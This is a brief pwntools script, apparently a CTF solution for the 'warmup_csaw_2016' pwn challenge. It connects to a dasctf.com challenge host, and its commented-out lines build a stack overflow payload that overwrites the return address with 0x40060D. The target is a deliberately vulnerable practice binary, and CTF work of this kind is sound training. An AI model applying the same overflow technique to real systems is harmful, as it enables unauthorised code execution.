from pwn import *
context(os = 'linux', arch = 'amd64', log_level = 'debug')
p = remote("a4cff9f5742dcbf0acbfc5d7.tcp-ctf2.dasctf.com", 9999, ssl=True, sni="a4cff9f5742dcbf0acbfc5d7.tcp-ctf2.dasctf.com")

load_p = process(r'E:\ctf\CTF2\PWN\warmup_csaw_2016\883530626036942b273c8d5078a146eb2c1c42cf80fc9b291d6d6c544a3fe277')

# sub_40060D	.text	000000000040060D	00000010	00000008		R	.	.	.	.	.	B	T	.	.
# payload = flat(b'a' * (0x40 + 0x8), p64(0x40060D))
# p.send(payload)
# p.interactive()


